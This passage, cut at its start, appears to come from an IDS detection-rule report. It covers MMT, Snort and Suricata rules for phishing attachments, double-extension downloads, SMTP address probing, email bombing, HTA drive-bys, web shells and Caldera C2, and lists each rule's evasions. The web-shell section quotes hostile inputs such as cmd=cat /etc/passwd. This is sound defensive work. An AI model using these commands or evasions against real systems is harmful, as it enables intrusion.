from billing@supplier-invoices.test to alice@lab.test with invoice-884213.docm declared as
application/vnd.ms-word.document.macroEnabled.12. When the user opens the document and enables content, its VBA macros
run the payload. The trace is real tool traffic (swaks through Postfix 3.7.11) with an inert attachment that holds no
VBA.

**Signal.** SMTP, client to server, the MIME part headers of the message. MMT 616 reads the SMTP_EXAMPLE plugin fields
content_type (lower-cased) and filename: a macro-enabled OOXML type (ends in macroenabled.12) or a file name ending in
an extension Outlook blocks (.exe .scr .hta .js .jse .vbs .lnk .msi .ps1 .bat .iso). Snort 1093455 and Suricata 1094455
match a Content-Type application/vnd.ms-*.macroEnabled.12; Snort 1093456 a name= or filename= ending in .docm, .xlsm or
.pptm; Suricata 1094456 a decoded MIME file name ending in one of ten macro-enabled extensions (.docm, .dotm, .xlsm,
.xltm, .xlam, .pptm, .ppsm, .potm, .ppam, .sldm). These types are registered only for documents that carry macros, so
the header says the attachment can run code.

**Rule logic.** MMT 616 (policy, class file-download-policy): two events, delay 0; event 1 em_616_risky on content_type
and filename (the plugin fills filename only for parts that name a file), event 2 prints the addresses. Constants: the
macroEnabled.12 types from the IANA media-types registry, the extension list from Microsoft's Outlook
blocked-attachments page. Snort 1093455 and 1093456 (both policy, class file-download-policy): tcp to ports 25 and 587,
flow to_server; 1093455 content "macroEnabled.12" as fast pattern plus a Content-Type PCRE, 1093456 content "name" plus
a filename PCRE. They read the raw reassembled payload because Snort's smtp buffers expose no MIME header buffer.
Constants: macroEnabled.12 and the three extensions from the IANA registry and its per-type registrations. Suricata
1094455 (policy, class file-download-policy): alert smtp, Content-Type, application/vnd.ms- and macroEnabled.12 each
within 40 bytes; 1094456 (policy, same class): file.name ending in m and a PCRE on the extension. Constants:
macroEnabled.12 and the extension list from Microsoft's Office 2007 resource-kit page. Lab: 1 alert for each rule on
phish-attachment.

**Look-alikes.** Legitimate macro workbooks and templates mailed by finance or engineering teams, and installers mailed
by IT (MMT 616 only, through its executable list), match by design: these are policy rules, not proof of malice.
Ordinary .docx, .xlsx and .pdf attachments do not. All five rules gave 0 on benign-mail and the gating default
scenarios; the http-exe-download look-alike, run as an informational or --extra trace, gave 0 because it is HTTP and
holds no macro document.

**Evasions.** All five miss macros in legacy binary .doc or .xls files, a macro document inside a zip, ISO or
password-protected archive, a renamed file with a generic type such as application/octet-stream, a link to the document
instead of an attachment (T1566.002) and STARTTLS. The Snort header PCREs can also miss MIME header folding or RFC 2231
encoded file names. Snort's smtp vba_data buffer could key on the decompressed VBA itself, but the inert lab attachment
has none, so no engine tests the macro content.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1566/001/ — spearphishing attachment with Office documents relying on user execution
- Attack: https://www.iana.org/assignments/media-types/media-types.txt — the registered macroEnabled.12 media types
- Detection: https://support.microsoft.com/en-us/office/blocked-attachments-in-outlook-434752e1-02d3-4e90-9124-8b81e49a8519 — Outlook blocks executable and script attachment types as a defence
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-info.rules — ET INFO 2019615 to 2019617 (AutoOpen macro via SMTP) and 2003325 (SMTP executable attachment)

**References.**
- ATT&CK: T1566.001 https://attack.mitre.org/techniques/T1566/001/ — Phishing: Spearphishing Attachment
- CAPEC: CAPEC-163 https://capec.mitre.org/data/definitions/163.html — Spear Phishing
- CVE: none found — searched: the ATT&CK technique pages fetched by the writers (user execution, no vulnerability)

### Rules 623, 1093460 and 1094460 — T1566.002 Phishing: Spearphishing Link (double-extension payload fetched over HTTP, SEToolkit-style)

**Attack.** A spearphishing email links the victim to an attacker page, a cloned document portal, whose "invoice.pdf"
link fetches invoice.pdf.exe; Windows hides the known .exe extension, so the user believes the file is a PDF and runs an
executable. The capture's protocol column is "-", so all three writers took it to hold the HTTP fetch of the linked
payload. The lab trace is a reimplementation (Apache 2.4.71 and curl, GET /invoice.pdf.exe returning an inert MZ stub)
of the dataset's SEToolkit site clone plus Metasploit payload; the mail that carries the link and the Metasploit session
are not covered.

**Signal.** HTTP, client to server, the request URI: the last path element ends in a document or image extension
directly followed by an executable or script extension (.pdf.exe, .doc.scr, .jpg.js ...), at the end of the path or
before the query. Distinctive because legitimate downloads name an executable once (AppSetup-2.4.1.exe), and a double
extension exists only to masquerade (T1036.007).

**Rule logic.** MMT 623 (heuristic, class file-download-policy): two events, delay 0; event 1
em_623_double_ext(http.uri) strips query and fragment, takes the last segment and checks both suffixes; event 2 prints
the addresses. Constants: the double-extension pattern from ATT&CK T1036.007, the executable list from Microsoft's
Outlook blocked-attachments page; the decoy list (pdf, doc, docx, xls, xlsx, ppt, pptx, rtf, txt, jpg, jpeg, png, gif,
zip) is lab-only. Snort 1093460 (heuristic, class file-download-policy): alert http, flow to_server, http_uri content
"." and a PCRE with first extensions txt, doc(x), xls(x), ppt(x), pdf, rtf, jp(e)g, png, gif and second extensions exe,
scr, lnk, hta, pif, vbs; lists from ATT&CK T1036.007 and ET sid 2035030. Suricata 1094460 (heuristic, class
file-download-policy): alert http, flow to_server, http.uri content "." and a PCRE with a longer second list (exe, scr,
pif, com, bat, cmd, vbs, vbe, js, jse, hta, msi, lnk); lists from ET Open emerging-hunting. Lab: 1 alert each on
phish-link-download. The executable-download policy rules of the HTTP2 capture (MMT 622, Snort 1093481, Suricata
1094480) also fire once on this trace, by design.

**Look-alikes.** Files carelessly named with two extensions by legitimate packagers (report.txt.js in a web bundle,
image.jpg.exe screensavers) would match; Snort and Suricata leave zip out of the first list, so self-extractors such as
data.zip.exe do not, while MMT includes zip. The http-exe-download look-alike (AppSetup-2.4.1.exe) gave 0 for all three
as a gating benign trace, as did benign-browse and the other default scenarios.

**Evasions.** All three miss a single-extension payload, Unicode right-to-left override names, a file name given only in
Content-Disposition, a zipped payload and HTTPS; MMT also misses URL-encoded dots (%2e). The cloned login page and the
phishing mail itself are not detected by these rules.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1566/002/ — spearphishing link leading to download of executables
- Attack: https://attack.mitre.org/techniques/T1036/007/ — double file extension masquerading (File.txt.exe shown as File.txt)
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/rules/emerging-info.rules — ET INFO double-extension downloads from Discord (sids 2035028 to 2035030)
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-hunting.rules — ET HUNTING 2035027 to 2035030 with the same document and executable lists

**References.**
- ATT&CK: T1566.002 https://attack.mitre.org/techniques/T1566/002/ — Phishing: Spearphishing Link; T1036.007 https://attack.mitre.org/techniques/T1036/007/ — Masquerading: Double File Extension
- CAPEC: CAPEC-163 https://capec.mitre.org/data/definitions/163.html — Spear Phishing
- CVE: none found — searched: the ATT&CK technique pages fetched by the writers (no vulnerability; the user runs the file)

### Rules 617, 1093465, 1093466 and 1094465 — T1589.002 Gather Victim Identity Information: Email Addresses (SMTP RCPT TO probing against Postfix)

**Attack.** The adversary validates guessed or harvested addresses against the victim's mail server: for each candidate
it sends MAIL FROM, RCPT TO and RSET (or VRFY/EXPN where allowed), never sending a message. The server answers 250 for
real mailboxes and 550 5.1.1 for unknown ones, which is the oracle. The lab trace is a reimplementation of the probing
(theHarvester collection and bulk-email-verifier checking in the dataset; the Snort writer modelled it on Metasploit
smtp_enum) against a real Postfix 3.7.11: one session probes 10 names, 5 accepted, 5 rejected, 10 RSET, no DATA.

**Signal.** SMTP. MMT 617, server to client, reads the SMTP_EXAMPLE plugin fields reply_code and reply_to: reply 550 to
a RCPT, VRFY or EXPN command, 4 times from one server to one client in 60 s across any number of sessions. Snort
1093465: server replies starting with 550, more than 3 to one client in 60 s; Snort 1093466: client RSET commands at
line start, more than 4 from one client in 60 s. Suricata 1094465: server replies with 550 and the enhanced code 5.1.1,
at least 3 to one client in 60 s. Distinctive because a sender who mistypes gets one or two rejections and rarely resets
a transaction, while an enumerator gets a 550 for every wrong guess and resets after every probe.

**Rule logic.** MMT 617 (threshold): left-nested four-event THEN chain, delay 0+ to 60 s; events 2 to 4 back-reference
ip.src.1 and ip.dst.1 and check with em_617_within that they fall within 60 s of event 1; one alert per window of 4
rejections (2 on email-enum). Constants: 550 from RFC 5321, the RCPT/VRFY/EXPN probes from nmap smtp-enum-users; 4 in 60
s is lab-only (3/60 s and 5/120 s were also tested). Snort 1093465 (threshold): tcp from ports 25 and 587, flow
to_client, content "550" depth 3, detection_filter by_dst count 3 in 60 s (2 alerts). Snort 1093466 (threshold): flow
to_server, content "RSET" and a line-anchored PCRE, detection_filter by_src count 8 in 60 s, because Snort 3.7.3
evaluates each client SMTP command twice, so count 8 alerts from the 5th RSET (6 alerts). Constants: 550 and RSET from
RFC 5321, RSET after each probe from Metasploit smtp_enum.rb; counts lab-only. Suricata 1094465 (threshold): tcp-pkt
from ports 25 and 587, flow to_client, content "550" then "5.1.1" within 6 bytes, detection_filter by_dst count 2 in 60
s (3 alerts); a stream rule matched only once per flow, hence tcp-pkt. Constants: 550 from Postfix mail_params.h and RFC
5321, 5.1.1 from RFC 3463 and Postfix smtpd_check.c; the 3-in-60-s threshold is the writer's choice from typical client
behaviour.

**Look-alikes.** A legitimate sender whose message lists several stale recipients, or a list server or outbound relay
delivering to removed accounts, reaches the 550 thresholds and is not told apart (Suricata's by_dst tracking makes the
relay itself the counted client); SMTP monitoring probes that reset repeatedly can trigger Snort 1093466. A single
mistyped address does not. All four rules gave 0 on benign-mail, email-bomb and every default scenario.

**Evasions.** Every rule misses probing slower than its threshold, probes spread over many source addresses, catch-all
servers that accept every recipient and bounce later, enumeration through other channels (OSINT, Exchange autodiscover)
and STARTTLS. VRFY/EXPN probing is untested in all engines (no lab trace); Snort and Suricata do not cover it, and
Suricata also misses 550 replies without the enhanced status code. A probe per connection without RSET evades Snort
1093466 but still counts in 1093465.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1589/002/ — gathering and validating victim email addresses, including active probing of services
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/master/modules/auxiliary/scanner/smtp/smtp_enum.rb — VRFY, then EXPN, then MAIL FROM/RCPT TO with RSET after each probe
- Detection: https://nmap.org/nsedoc/scripts/smtp-enum-users.html — enumeration by RCPT, VRFY and EXPN and the server replies it reads
- Detection: https://www.rfc-editor.org/rfc/rfc5321.txt — section 7.3, address harvesting through mailbox verification and the 550 reply

**References.**
- ATT&CK: T1589.002 https://attack.mitre.org/techniques/T1589/002/ — Gather Victim Identity Information: Email Addresses
- CAPEC: none found — searched: fetch_intel.py T1589.002 --capec (Snort writer: only the Pretexting pattern via parent T1589 is mapped, and it does not describe SMTP probing)
- CVE: none found — searched: the ATT&CK technique pages fetched by the writers (protocol behaviour, no vulnerability)

### Rules 618, 619, 1093470 and 1094470 — T1667 Email Bombing (swaks flood of one mailbox over SMTP on TCP)

**Attack.** The adversary floods one mailbox with hundreds of messages in quick succession to bury legitimate mail,
often before a fake help-desk call. In the lab swaks sends 100 messages to alice@lab.test through Postfix 3.7.11 in
about 4.5 s, one TCP connection and SMTP session per message; this is real tool traffic. The capture's protocol column
says TCP, so the writers assume SMTP over TCP from one host.

**Signal.** MMT 618: TCP SYNs to the mail ports 25, 465 and 587, 50 from one client to one server in 10 s, which also
works when the content is hidden by STARTTLS or implicit TLS. MMT 619 reads the SMTP_EXAMPLE plugin field rcpt_to: RCPT
TO for the same recipient from one client to one server 20 times in 60 s. Snort 1093470: client DATA commands, more than
30 from one client in 10 s. Suricata 1094470: client "MAIL FROM:" commands on TCP port 25, at least 30 from one source
in 60 s. Distinctive because MTAs deliver over few cached connections and one copy per recipient, ordinary clients
submit a few messages a minute, and recipient probing (T1589.002) never sends DATA.

**Rule logic.** MMT 618 and 619 (both threshold): delay-0 two-event rules whose event 1 calls an em_ counter over
meta.utime in a fixed 4096-slot table keyed by the IPv4 client-server pair (618, on tcp.flags == 2) or the pair plus a
hash of the lower-cased recipient (619); each alerts once when it reaches the threshold and restarts after the window (1
alert each on email-bomb; 618 fires on the 50th SYN, 2.2 s in). Constants: port 25 from RFC 5321, ports 465 and 587 from
the nmap smtp-enum-users page, RCPT TO from RFC 5321 and the swaks source; 50 in 10 s and 20 in 60 s are lab-only (20/10
s, 100/60 s, 10/60 s and 50/60 s also passed). Snort 1093470 (threshold): tcp to ports 25 and 587, flow to_server,
content "DATA" and a line-anchored PCRE, detection_filter by_src count 60 in 10 s, doubled because Snort 3.7.3 evaluates
each client SMTP command twice, so it alerts from the 31st DATA (70 alerts). DATA from RFC 5321; the count is lab-only.
Suricata 1094470 (threshold): tcp to port 25, flow to_server, content "MAIL FROM|3a|" nocase, threshold type both
by_src, count 30 in 60 s (1 alert); MAIL FROM and port 25 from RFC 5321, the count is the writer's choice.

**Look-alikes.** Internal relays, smarthosts, newsletter and ticketing platforms flushing a queue, and monitoring alert
storms to one mailbox (619) can reach the thresholds; no rule tells them apart, and the Snort and Suricata writers
advise exempting known relays. Ordinary mail, list fan-out to many recipients and browser connection bursts (port 80 or
443, browser-cdn-burst run as informational for 618) do not match. All four rules gave 0 on benign-mail, email-enum and
every default scenario.

**Evasions.** Distributed list bombing (many subscription sites each sending a few confirmations, the real-world form
ATT&CK describes) stays under every per-source threshold and is missed by all four; so is a single-host flood slower
than the thresholds. One connection carrying many messages evades 618 but not 619; STARTTLS or port 465 evade 619,
1093470 and 1094470 but not 618; port 587 evades 1094470; BDAT/CHUNKING instead of DATA evades 1093470. MMT does not
count IPv6.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1667/ — email bombing: hundreds or thousands of messages in quick succession; DET0355 AN1009 counts excessive connections or inbound messages in mail logs
- Detection: https://www.postfix.org/postconf.5.html#smtpd_client_connection_rate_limit — Postfix per-client connection and message rate limits as the server-side defence
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-info.rules — ET INFO 2000328 counts mail from: per source with a threshold

**References.**
- ATT&CK: T1667 https://attack.mitre.org/techniques/T1667/ — Email Bombing
- CAPEC: none found — searched: fetch_intel.py T1667 --capec (Snort writer, no pattern mapped)
- CVE: none found — searched: the ATT&CK technique pages fetched by the writers (volume abuse, no vulnerability)

### Rules 620, 626, 1093475, 1093476 and 1094475 — T1189 Drive-by Compromise (HTML Exploit I: HTA delivery and the Shadyantra landing request over HTTP)

**Attack.** The victim browses to an exploit-kit landing page; the dataset names Shadyantra, a Phoenix-style PHP kit
whose exploitselector.php fingerprints the browser and serves a matching exploit page. "HTML Exploit I - HTML Compiler"
delivers an HTML Application: a page with an HTA:APPLICATION element and VBScript that mshta.exe runs outside the
browser sandbox, creating WScript.Shell to run commands. The G2 lab trace is a reimplementation of that delivery (Apache
2.4.71, an inert HTA titled "Flash Player Update"); the kit itself was not run, and its exploit pages are
operator-supplied. The landing-request rules were tested on separate traces: a crafted pcap for MMT 626 and a cyberlab
reimplementation of the landing request for Snort 1093476.

**Signal.** HTTP. Server to client, the HTA response: MMT 620 matches a Content-Type: application/hta header or the
`<hta:application` element in a non-request HTTP segment; Snort 1093475 the `<hta:application` element in the response body;
Suricata 1094475 that element and a WScript.Shell object in one body. HTA is a Windows desktop-application format no web
page needs, and servers send application/hta only to hand the file to mshta. Client to server, the kit: MMT 626 and
Snort 1093476 match a request URI containing exploitselector.php, the landing-script name documented in the kit's
README.

**Rule logic.** MMT 620 (policy, class file-download-policy): two events, delay 0; em_620_hta scans http.p_data bounded
by http.p_data_len, skips requests and matches the tag or the header value; application/hta and the tag come from
Microsoft's Introduction to HTML Applications. MMT 626 (signature): two events, delay 0; event 1 searches the http.uri
path, before ? or #, for exploitselector.php (case-insensitive); constant from the Shadyantra README line 21. Snort
1093475 (policy, class file-download-policy): alert http, flow to_client, file_data content `"<hta:application"` nocase;
tag from the same Microsoft page. Snort 1093476 (signature): flow to_server, http_uri content "/exploitselector.php"
nocase; constant from the Shadyantra README. Suricata 1094475 (policy, class file-download-policy): alert http, flow
to_client, file.data content `"<hta|3a|application"` and "WScript.Shell", both nocase; tag from Microsoft's HTA reference,
WScript.Shell from ET Open emerging-hunting. No Suricata rule for the kit URI: the Suricata writer found the Shadyantra
GitHub page cited by the lab README returning 404, so no tool constant was citable. Lab: 620, 1093475 and 1094475 1
alert each on driveby-html-compiler; 626 0 there (the lab has no kit URL) and 1 on the crafted trace; 1093476 2 on its
reimplementation trace.

**Look-alikes.** Intranet HTA admin tools served from a web server fire the three policy rules by design. No benign
product ships a script named exploitselector.php. All five rules gave 0 on benign-browse, the default scenarios and the
extra negatives; the http-exe-download look-alike, run as informational or --extra for the policy rules, gave 0. That
beetlestance/Exploit-Kit---Shadyantra is the dataset's tool is an assumption (same name, a PHP kit on Apache).

**Evasions.** An HTA served compressed or chunked so that the tag is not in clear text, delivery inside an archive,
mshta fetching a remote .hta and HTTPS evade all three HTA rules; script that builds "WScript.Shell" from pieces, or an
HTA that uses another object, evades Suricata 1094475. A renamed landing script, a redirector or a rewritten path evades
626 and 1093476, and neither covers the exploit pages the kit serves.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1189/ — drive-by compromise via a visited website
- Attack: https://attack.mitre.org/techniques/T1218/005/ — mshta executes .hta files
- Attack: https://raw.githubusercontent.com/beetlestance/Exploit-Kit%2D%2D%2DShadyantra/c1f083880a4e610182420a2a395398e30ff1204a/README.md — the kit README: clients open /shadyantra/exploitselector.php (line 21)
- Detection: https://learn.microsoft.com/en-us/previous-versions/ms536496(v=vs.85) — the hta:application tag and the Content-Type: application/hta header servers must return
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-info.rules — ET INFO 2022520 "Possible HTA Application Download" keys on the .hta URI

**References.**
- ATT&CK: T1189 https://attack.mitre.org/techniques/T1189/ — Drive-by Compromise; T1218.005 https://attack.mitre.org/techniques/T1218/005/ — System Binary Proxy Execution: Mshta
- CAPEC: none found — searched: fetch_intel.py T1189 --capec (Snort writer, no pattern mapped)
- CVE: none found — searched: the ATT&CK technique pages fetched by the writers and the Shadyantra README (exploits are operator-supplied; none named)

### Rules 621, 622, 626, 1093480, 1093481, 1093482 and 1094480 — T1189 Drive-by Compromise (HTML Exploit II: meta refresh to an executable download over HTTP)

**Attack.** The exploit-kit page forces a download: its HTML carries a meta refresh whose target is an executable, so
the browser fetches payload.exe without a click, and the server returns a Windows PE file for the user to run. The same
last step ends a phishing-link chain (T1566.002). The lab trace is a reimplementation (Apache 2.4.71, /download.html
refreshing to /payload.exe, an inert stub that is MZ plus text with no PE header), not Shadyantra output; the kit
landing request is covered by the same MMT 626 and a second Snort copy, 1093482, tested on the traces described under
HTML Exploit I.

**Signal.** HTTP, server to client. MMT 621 and Snort 1093480: an HTML body with `<meta http-equiv="refresh">` whose url=
target ends in an executable or script extension, a download started without user choice. MMT 622, Snort 1093481 and
Suricata 1094480: a response body that starts with the DOS/PE magic MZ, a policy alert for any Windows executable over
clear-text HTTP. Client to server, MMT 626 and Snort 1093482: a request for exploitselector.php. Download pages normally
offer a link the user clicks, which is what tells the refresh rules apart from ordinary installers.

**Rule logic.** MMT 621 (heuristic, class file-download-policy): two events, delay 0; em_621_refresh_exe scans
http.p_data for each http-equiv attribute and checks refresh, url= and the target suffix inside one tag; the Refresh
state comes from the WHATWG HTML spec, the extension list from Microsoft's Outlook blocked-attachments page. MMT 622
(policy, class file-download-policy): em_622_pe requires a payload starting HTTP/ and MZ as the first two body bytes
after the blank line, so headers and body start must share a segment; MZ from the DOS MZ executable reference. MMT 626
(signature): as for HTML Exploit I. Snort 1093480 (heuristic, class file-download-policy): alert http, flow to_client,
file_data content "http-equiv" and a meta-refresh PCRE ending in exe, scr, hta or lnk; refresh from MDN, extensions from
ATT&CK T1036.007. Snort 1093481 (policy, class file-download-policy): file_data content "MZ" depth 2, from ET sid
2018959. Snort 1093482 (signature): http_uri "/exploitselector.php", from the Shadyantra README. Suricata 1094480
(policy, class file-download-policy): alert http, flow to_client, file.data content "MZ" startswith, from ET sid
2018959. No Suricata meta-refresh or kit-URI rule: the Suricata writer chose the MZ policy rule and could not cite a
Shadyantra constant (404). Lab: 621, 622, 1093480, 1093481 and 1094480 1 alert each on driveby-exe-download.

**Look-alikes.** The MZ rules fire on every clear-text executable download: 2 alerts each for MMT 622, Snort 1093481 and
Suricata 1094480 on the http-exe-download look-alike (installer and update, the policy base rate) and 1 each on
phish-link-download. MMT 621 and Snort 1093480 gave 0 on that look-alike because the vendor page uses a click link; a
vendor page that auto-starts its installer with a meta refresh ("your download will begin shortly") would match them.
benign-browse and the default scenarios gave 0 for every rule.

**Evasions.** JavaScript redirects (location.href, a hidden iframe, a download attribute) instead of a meta refresh
evade 621 and 1093480; executables inside zip, ISO or MSI containers, chunked or compressed bodies, encoded second
stages and, for MMT 622, headers and body in separate segments evade the MZ rules. HTTPS evades all of them. ET's MZ
plus `PE\0\0` check would miss the lab stub, so the MZ rules deliberately check MZ only.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1189/ — drive-by compromise, payload delivered on visiting a page
- Attack: https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/meta/http-equiv — http-equiv refresh redirects the browser
- Detection: https://html.spec.whatwg.org/multipage/semantics.html#attr-meta-http-equiv-refresh — the Refresh state navigates to the url= target
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/rules/emerging-policy.rules — ET POLICY "PE EXE or DLL Windows file download HTTP" (sid 2018959), file_data MZ at the start

**References.**
- ATT&CK: T1189 https://attack.mitre.org/techniques/T1189/ — Drive-by Compromise; T1566.002 https://attack.mitre.org/techniques/T1566/002/ — Phishing: Spearphishing Link
- CAPEC: none found — searched: fetch_intel.py T1189 --capec (Snort writer, no pattern mapped)
- CVE: none found — searched: the ATT&CK technique pages fetched by the writers (no exploit is named; the lab payload is a file download)

### Rules 624, 625, 1093485, 1093486, 1093487, 1094485, 1094486 and 1094487 — T1505.003 Server Software Component: Web Shell (cmd-parameter shell driven over HTTP)

**Attack.** The adversary has planted a web shell, a server-side script that passes a request parameter to the operating
system, and drives it over HTTP: each request carries a command in a cmd parameter and the response returns its output.
In the lab curl sends ?cmd=id, ?cmd=whoami and a POST cmd=cat%20/etc/passwd to an inert CGI on Apache 2.4.71 that
answers uid=0(root) gid=0(root) groups=0(root). The trace is a reimplementation; the dataset names Metasploit command
shells, whose own payloads (meterpreter over HTTP, encoded bodies) would not match these rules, as the MMT writer notes.

**Signal.** HTTP. Client to server: a parameter named cmd in the query string or a form body; MMT 624 accepts any value,
Snort 1093485 (URI) and 1093486 (body) require id, whoami or cat /etc/passwd, Suricata 1094486 (URI) and 1094487 (body)
one of id, whoami, uname, pwd, ifconfig, netstat, cat, ls. Server to client: the id(1) output shape uid=N(name)
gid=N(name), anywhere in the content for MMT 625 and Snort 1093487, at the start of the body for Suricata 1094485. Web
applications do not take shell commands as parameters, and web pages do not return a process identity line.

**Rule logic.** MMT 624 (heuristic): two events, delay 0; em_624_cmd scans http.p_data bounded by http.p_data_len,
accepts only requests, searches the request line and then the body after the blank line; the cmd name comes from the
Kali simple-backdoor.php shell. MMT 625 (signature): em_625_id_output skips requests and finds uid= with digits and (,
then gid= with digits and ( within 80 bytes; uid=, gid= and groups= from coreutils id.c. Snort 1093485, 1093486 and
1093487 (all heuristic): alert http; 1093485 flow to_server, http_uri content "cmd=" and a PCRE on the value; 1093486
the same on http_client_body; 1093487 flow to_client, file_data content "uid=" and a PCRE for uid=N(name) gid=N(.
Constants: cmd and cat /etc/passwd from simple-backdoor.php, whoami from ATT&CK T1033, uid= and gid= from coreutils
id.c. Suricata 1094485 (signature): flow to_client, file.data "uid=" startswith, " gid=" within 40 and an anchored PCRE;
1094486 and 1094487 (heuristic): http.uri and http.request_body content "cmd=" and a PCRE on the value. Constants: uid=
and gid= from coreutils id.c, cmd= from ET Open emerging-web_server; the command list is lab-only. Lab on webshell: 624
3 and 625 2; 1093485 2, 1093486 1, 1093487 2; 1094485 2, 1094486 2, 1094487 1.

**Look-alikes.** Applications with a legitimate cmd parameter (router, NAS and appliance UIs, some admin consoles, CTF
sites) match MMT 624 for any value, and the Snort and Suricata request rules only when the value is one of their
commands. A documentation page that quotes id output matches MMT 625 and Snort 1093487; Suricata 1094485 stays silent
unless the body starts with it. All eight rules gave 0 on benign-browse, the default scenarios and the extra negatives.

**Evasions.** All miss other parameter names (c, exec), commands sent in headers or cookies, encoded or encrypted shells
(China Chopper, Behinder, Godzilla, base64 bodies) and HTTPS. The request rules of Snort and Suricata miss commands
outside their lists; the output rules miss commands other than id, Windows output (whoami returns domain\user) and, for
MMT 625, uid= and gid= split across segments.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1505/003/ — web shells placed on web servers for persistent access and command execution
- Attack: https://gitlab.com/kalilinux/packages/webshells/-/raw/kali/master/php/simple-backdoor.php — reads the cmd parameter and runs it; usage ?cmd=cat+/etc/passwd
- Detection: https://github.com/nsacyber/Mitigating-Web-Shells — NSA/ASD web-shell detection guidance
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-attack_response.rules — GPL 2101882 and 2100498 "id check returned" match uid= and gid= in responses
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-web_server.rules — ET 2017734 and 2022348 match cmd= web shells

**References.**
- ATT&CK: T1505.003 https://attack.mitre.org/techniques/T1505/003/ — Server Software Component: Web Shell; T1033 https://attack.mitre.org/techniques/T1033/ — System Owner/User Discovery
- CAPEC: CAPEC-650 https://capec.mitre.org/data/definitions/650.html — Upload a Web Shell to a Web Server
- CVE: none found — searched: the ATT&CK technique pages fetched by the writers (post-compromise tool, no vulnerability)

### Rules 630, 631, 640, 1093520, 1093521, 1094520 and 1094521 — T1041 Exfiltration Over C2 Channel (Caldera Sandcat agent over HTTP)

**Attack.** A MITRE Caldera Sandcat agent (gocat) talks to its C2 server over plain HTTP. Each beacon is a POST to the
fixed path /beacon whose body is the base64 of the agent profile JSON; the results beacon adds the output of executed
abilities to that JSON, so collected data leaves inside the C2 channel. The agent fetches payloads with POST
/file/download (headers file, platform, paw) and uploads files with a multipart POST /file/upload (X-Paw, X-Request-Id).
The lab trace (g3-http-c2/caldera.pcap) is a reimplementation of Sandcat's api.go wire bytes, not the Go agent; its
results beacon (frame 28) carries base64 of plain text rather than of JSON, and it sends lowercase header names where Go
canonicalises them. MMT also crafted a one-segment beacon trace to test property 640.

**Signal.** HTTP, agent to C2. MMT 630 and 640, Snort 1093520: POST, URI exactly /beacon, body starting "eyJ", the
base64 of the JSON opening {". Suricata 1094520: the same POST /beacon with a body made only of base64 characters (at
least 16). MMT 631: POST /file/download or /file/upload with a paw: or X-Paw: header line. Snort 1093521 and Suricata
1094521: POST /file/download with the header names file, platform and paw. Distinctive because the paths and the "paw"
agent-id header are hard-coded in api.go, and analytics endpoints named /beacon (navigator.sendBeacon) post JSON or form
data in clear, not base64.

**Rule logic.** MMT 630 (signature): THEN property over 0-2 s, event 1 http.method POST and http.uri /beacon, event 2 a
later segment of the same connection (ip.src, ip.dst, tcp.src_port bound) whose tcp.p_payload starts with eyJ. MMT 640
(signature, in file 630): delay-0 single-packet property, POST /beacon with \r\n\r\neyJ in the same segment; it was
added because 630's event 2 did not match on event 1's own packet. MMT 631 (signature): delay-0 THEN, method POST with
either URI, then a case-insensitive bounded scan of tcp.p_payload for \npaw: or \nx-paw:. Snort 1093520 and 1093521
(signature, one file): `alert http`, `flow:to_server,established`, http_method POST; 1093520 `http_uri` "/beacon" depth
7 with `bufferlen:7` and `http_client_body` "eyJ" depth 3; 1093521 `http_uri` "/file/download" depth 14, `http_header`
"platform:" nocase and pcre for ^paw: and ^file: (case-insensitive). Suricata 1094520 and 1094521 (signature, one file):
`alert http`, `flow:established,to_server`, http.method POST, http.uri with bsize and the exact path; 1094520 adds a
http.request_body pcre ^[A-Za-z0-9+/]{16,}={0,2}$, 1094521 three http.header_names contents framed by CRLF. No rule pins
a port. All constants (paths, header names, the base64 JSON body) come from Sandcat api.go at a pinned commit. Lab
counts: MMT 630 2, 640 1 (crafted trace), 631 1; Snort 1093520 2, 1093521 1; Suricata 1094520 3 (it also matches the
lab's plain-text results beacon), 1094521 1.

**Look-alikes.** Web analytics beacons to /beacon (JSON bodies) and generic /file/download or /file/upload endpoints (no
paw header). All three engines gave 0 alerts on the 12 default scenarios, the lab benign browsing and the other G3
traces. MMT 630 and Snort 1093520 fired 5 times on another group's Caldera trace (caldera-http/caldera-beacon.pcap), a
true positive. A site that posts base64 JSON to exactly /beacon would match the /beacon rules.

**Evasions.** Sandcat over HTTPS, or another contact (DNS, gist, Slack, websocket, gRPC), hides all seven rules; a
recompiled agent with another beacon path or header name evades them. The exfil-specific /file/upload request is covered
only by MMT 631 and is UNTESTED (no trace carried it); Snort and Suricata do not cover it. The lab's plain-text results
beacon is missed by MMT 630 and Snort 1093520 by design (they follow the source's base64 JSON). MMT 630 misses a body
delayed more than 2 s; 631 misses headers split into a second segment.

**Sources.**
- Attack: https://raw.githubusercontent.com/mitre/sandcat/1a688193ede137bb62d99084823fefd06d7f3e7d/gocat/contact/api.go — Sandcat HTTP contact: /beacon, base64 JSON body, results beacon, /file/download and /file/upload headers
- Attack: https://attack.mitre.org/techniques/T1041/ — data stolen over the existing C2 channel
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-malware.rules — ET MALWARE Golang/Sandcat Plugin Activity (POST), sid 2043217 (POST /beacon, Go UA, body starting eyJ)
- Detection: https://attack.mitre.org/techniques/T1041/ — detection strategy DET0348, analysis of outbound C2 traffic content and volume

**References.**
- ATT&CK: T1041 https://attack.mitre.org/techniques/T1041/ — Exfiltration Over C2 Channel
- CAPEC: none found — searched: fetch_intel.py T1041 --capec (MITRE CAPEC STIX bundle, no pattern maps to T1041)
- CVE: none found — searched: ATT&CK T1041 page, Sandcat source, ET rule metadata (a C2 framework feature, no vulnerability)

